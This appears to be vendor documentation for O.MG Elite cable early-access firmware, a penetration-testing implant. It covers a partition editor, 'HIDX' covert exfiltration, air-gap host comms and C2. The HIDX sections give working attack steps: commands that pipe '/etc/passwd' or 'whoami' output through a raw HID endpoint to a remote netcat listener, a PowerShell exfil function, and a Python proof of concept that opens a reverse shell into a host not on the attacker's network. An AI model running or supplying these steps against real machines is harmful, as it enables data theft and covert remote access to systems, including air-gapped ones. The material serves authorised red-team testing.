# Elite Early Access #
This page contains status and instructions for the Elite features. All of these features require that you flash v3, which can be selected in the Web Flasher. Discussion, testing, and latest info around these features will happen inside the #beta-firmware-testing channel on our [discord](https://hak5.org/discord). 

- Elite Features:
  * [Partition Editor (increase payload slots)](#partition-editor-increase-payload-slots)
  * [Air Gap Host Comms (HIDX)](#air-gap-host-comms-hidx)
  * [C2](#c2)

# Partition Editor (increase payload slots) #
The Partition Editor allows you to re-allocate flash storage space to whichever features you expect to use most, and is available on every Plus and Elite device.
Note: the partition editor will erase and re-create any stored data on your device.

To access the Partition Editor, go to the Settings -> Debug menu, and click on the Partition Editor button.

This will let you choose the number of Payload Slots and their Size. Any remainder is allocated to the Keylogger.
The default layout is 7 Slots, and Medium Size.

If you wish to save larger payloads, simply increase the Size.

When you apply the change, your device will apply the new values and reboot.

# HIDX #
HIDX is the shorthand/codename we are using during development to describe the multiple functions surrounding Covert Exfil and Air Gap Host Comms. 

## HIDX - Covert Exfil
Using the USB control channel to accept data from the target host, the O.MG Elite device will write the received data to its internal storage.
Received data can be stored onto the OMG device itself or you can use the OMG device as a proxy to relay received information to a waiting listener.

To configure HIDX - Covert Exfil, you have to browse your OMG devices web interface: 
- For storing exfiltrated data on your OMG device, use the WebUI to run the partition editor, under SETTINGS -> DEBUG -> PARTITION EDITOR and choose a file size for the "hidxfile". 

![HIDX partition](https://imgur.com/1rJldAe.png)

Then navigate to the SETTINGS' NET tab, scroll down to the bottom, enable HIDX and select "file" in the file vs socket toggle.

- If you want to use the OMG device as a proxy for exfiltrated data, open up SETTINGS and navigate to the bottom of the NET tab. Configure HIDX to an IP-address and port the OMG device can reach and start HIDX by toggleing the switch.

![HIDX menu](https://imgur.com/eUziIgD.png)

Afterwards, data can be received via the listening host.

## Covert-Exfil in action ##
After you have configured HIDX to your need, exfiltrating data is easy and straight forward:
- **Linux**: If your target is a Linux host, exfiltrating data is as easy as piping output to the OMG device. Depending on the distro, elevated privileges may be required. After inserting the OMG device, you have to identify the endpoint: ```dmesg|grep hidraw|grep hiddev|grep input2|tail -n1|awk -F ',' '{print $2}'|awk -F ':' '{print $1}'```. Depending on the output, exfiltration is as easy as piping the output to the defined endpoint: ```echo output > /dev/hidraw3```.
- **Windows**: If your target is a Windows host, exfiltration can be performed by importing the HIDXExfil POC via powershell, which can be downloaded [here](https://github.com/O-MG/O.MG-Firmware/tree/beta/tools/HIDX/powershell). Afterwards you can exfiltrate data by piping output to the function: ```whoami | HIDXExfil```. For more advanced usage, refer to the POCs' description. 


## HIDX - Air Gap Host Comms
Using the USB control channel to accept data from the target host, the O.MG Elite device will relay the data over it's wifi radio to a connected "Catcher" server. This can be operated to send data from target, to target, or as a bi-directional data transfer pathway (ex: reverse shell).

Right now as part of Early Access, Linux systems are supported as part of our reference implementations. Other operating systems coming later, however any operating system that supports raw HID access from the operating can be supported. 

Please note due to limitations of the USB Specification, the maximum size of a packet sent over the Air Gap Comms system is 64 bytes at this time. Keep below that size to ensure you do not cause a reset on the USB Bus.

### Identifying the endpoint ### 

After plugging in your OMG Device you must identify the HID Endpoint to use. Setting a specific VID/PID can help with this identification and can be used to automate process. These instructions demonstrate how to manually identify the device.

On Linux you can run the `dmesg` command to identify which HID Device:
![HID Device Mapping](https://i.imgur.com/fUlsnck.png)
OMG Elite devices come with three HID endpoints, the HID endpoint you want to pick the last device listed in the logs. In this example _0003:D3C0:D34d.033_ identifies as raw HID device `hidraw3`. Make sure to identify which device it is as different targets may have existing raw HID devices. 

For these examples, we will be using `/dev/hidraw3`. 

### Creating the Destination Listener  ###

Any language or tool that supports a listening TCP socket can be used with the OMG Air Gap Comms. The easiest example is utilizing `nc` (netcat) to create a persistent listener to get and send traffic.

To begin, from the OMG Device Web Interface and navigate to Settings->Net to configure the HIDX options. Enter a IPv4 address and port in the HIDX section of the interface, enable HIDX at Boot, and then hit apply. Please note you may need to restart the cable after applying. In our examples we will use port 1234.

_Keep in mind: The address and port you defined for HIDX need to be reachable via your OMG device._

On the destination host for a simple listener you can do the following

```bash
nc -kvl 0.0.0.0 1234
```
(Note, `ncat` provides additional features such as showing source IP connection)

More advanced connections can be possible utilizing custom tooling in the language of your choice and you can even design a custom (ascii) protocol for target and destination to communicate over. More advanced examples may be available in the [`tools/HIDX`](https://github.com/O-MG/O.MG-Firmware/tree/beta/tools/HIDX) folder of the GitHub Firmware Repository.

### Directional Access ### 

The raw HID endpoint can be directional or unidirectional. Directional access can be used for payloads to exfiltrate data as part of your payload. As a simple proof of concept you can directly write to the socket using `echo` or `cat`.

On the Target Host also known as the USB Host (Since the OMG Device is plugged in):
```bash
cat /etc/passwd > /dev/hidraw3
```
Will send the contents of `/etc/passwd` over the device to your configured destination.

### Bidrectional Access ### 

A proof of concept is provided in the [`tools/HIDX`](https://github.com/O-MG/O.MG-Firmware/tree/beta/tools/HIDX) folder which provides an example of how to connect Using the example code `hidhostpoc.py` you can create a reverse shell allowing full access into a host not connected to the same network as yourself. 

To launch you need python3, no other dependencies are required at this time. Run the following command with the appropriate hid endpoint.  

```bash
python3 hidhostpoc.py /dev/hidraw3
```
When running `hidhostpoc.py` without any endpoint defined, it tries to use the correct one automatically.
You should see the following a output if successful:
```
Ready
In Listener
Running...
```
From there on your target host:
[args: keep alive, verbose, listen]
```bash
nc -kvl 0.0.0.0 1234`
Listening on 0.0.0.0 1234
```
Wait for the OMG Device to connect you will see:
```
Connection received on 0 34132
```
Where `34132` is a random ephimeral port. Once the OMG Device is connected you can run commands, you may need to hit enter twice to ensure command is sent. 

# C2 #
Control your O.MG Devices from anywhere. Control a fleet of them if you need!

The latest Web UI on O.MG Devices have proven to be extremely powerful while also being very easy to use. But it requires that you connect your controlling device to the O.MG Device’s webserver. (either over an Access Point created by the O.MG Device, or on an existing wifi network where the O.MG Device is connected to). With C2, the O.MG Device can be configured to connect out to a C2 server. Your controlling device will then communicate directly with the C2 server, allowing you to control your O.MG Device from anywhere.

>**⚠️Early Access**: C2 is under active development and will be the final feature we finish. This is because our goal is to support 100% of the features of our WebUI inside the C2 as well. So having all of them complete is a prerequisite. Once our implementation is finished, we will hand it over to Hak5 so they can integrate it into Hak5 Cloud C2 as well.
